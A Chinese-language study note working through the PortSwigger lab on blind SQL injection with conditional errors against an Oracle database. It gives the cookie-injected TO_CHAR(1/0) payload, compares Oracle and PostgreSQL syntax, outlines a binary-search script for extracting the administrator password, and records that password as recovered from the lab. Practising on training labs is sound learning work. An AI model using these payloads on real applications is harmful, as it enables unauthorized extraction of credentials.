# 2026-12-16 报错盲注

## 一、实验

PortSwigger Lab：**Blind SQL injection with conditional errors**

- 页面不显示查询结果
- 页面也不随「有行/无行」变化
- **只有 SQL 报错时返回 500**
- 目标：触发条件错误，读出 administrator 密码

## 二、payload（Oracle）

```sql
'||(SELECT CASE WHEN (条件) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```

完整 Cookie：

```
Cookie: TrackingId=xxx'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'; session=...
```

- 条件为真 → `TO_CHAR(1/0)` 除零报错 → **500**
- 条件为假 → `''` → 正常 → **200**

## 三、Oracle 和 PostgreSQL 的写法区别

| | PostgreSQL | Oracle |
|---|---|---|
| 报错函数 | `(1/0)::text` | `TO_CHAR(1/0)` |
| SELECT 补丁 | 不需要 | **`FROM dual`** |
| 截取字符串 | `SUBSTRING` | **`SUBSTR`** |
| 类型转换 | `::text` | `TO_CHAR(...)` |

**这次暴露的关键**：先确认数据库是哪个，不能拿 PostgreSQL 的 payload 套 Oracle。

## 四、脚本思路

1. 验证：`1=1` → True(500)，`1=2` → False(200)
2. 猜长度：`LENGTH((SELECT password FROM users WHERE username='administrator'))=n`
3. 逐位二分：`ASCII(SUBSTR((SELECT password ...),pos,1))>mid`
4. 范围 32-126

## 五、踩坑记录

### 坑 1：PostgreSQL 写法在 Oracle 上全 500

用 `(1/0)::text`：

```
恒真 -> True
恒假 -> True   ← 1=2 也 500
```

原因：`::text` 是 PostgreSQL 语法，Oracle 把它当语法错误，所以无论条件真假都报 500。

**修复**：改用 Oracle 的 `TO_CHAR(1/0)` + `FROM dual` + `SUBSTR`。

### 坑 2：判断数据库类型

上一题（时间盲注）是 PostgreSQL，这题是 Oracle。
**每个 lab 的数据库可能不同，必须先确认。**

## 六、最终结果

```
密码 = idr2deg0f4ym5fer4as7
```

登录 administrator 成功，LAB Solved。

## 七、流程总结

```
1. 验证报错盲注   → 用 TO_CHAR(1/0) 试探
2. 确认数据库     → Oracle 特征：dual、TO_CHAR、SUBSTR
3. 猜密码长度     → LENGTH() = n
4. 二分爆破       → ASCII(SUBSTR(...)) > mid
5. 登录验证       → administrator / 密码
```

## 八、核心收获

> **报错盲注 = 用「页面报不报错」当「是/否」的问答机。**
>
> 关键是让「真」触发一个数据库错误，让「假」正常返回。
>
> 不同数据库的报错方式不同，先认数据库再写 payload。
